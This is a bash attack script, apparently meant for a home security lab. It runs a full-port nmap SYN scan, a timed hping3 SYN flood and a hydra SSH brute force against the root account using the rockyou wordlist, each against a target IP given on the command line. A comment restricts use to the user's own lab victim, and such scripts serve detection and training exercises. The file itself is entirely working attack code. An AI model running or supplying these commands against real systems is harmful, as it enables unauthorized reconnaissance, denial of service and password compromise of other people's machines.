#!/usr/bin/env bash
# Run on the KALI machine against YOUR OWN lab victim only.
# Usage: ./attack_scripts.sh <victim-ip> <scan|syn|ssh|all>
set -u
TARGET="${1:?usage: $0 <victim-ip> <scan|syn|ssh|all>}"
MODE="${2:-all}"

scan() {
  echo "[*] Port scan (nmap SYN scan, all ports)"
  nmap -sS -p- --min-rate 1000 "$TARGET"
}

syn() {
  echo "[*] SYN flood for 30s (hping3, ~1000 pkt/s, no spoofing)"
  timeout 30 hping3 -S -p 80 -i u1000 "$TARGET"
}

ssh_brute() {
  echo "[*] SSH brute force for 60s (hydra)"
  WL=/usr/share/wordlists/rockyou.txt
  [ -f "$WL" ] || { [ -f "$WL.gz" ] && sudo gunzip -k "$WL.gz"; }
  timeout 60 hydra -l root -P "$WL" -t 4 "ssh://$TARGET"
}

case "$MODE" in
  scan) scan ;;
  syn)  syn ;;
  ssh)  ssh_brute ;;
  all)  scan; sleep 5; syn; sleep 5; ssh_brute ;;
  *) echo "unknown mode: $MODE"; exit 1 ;;
esac
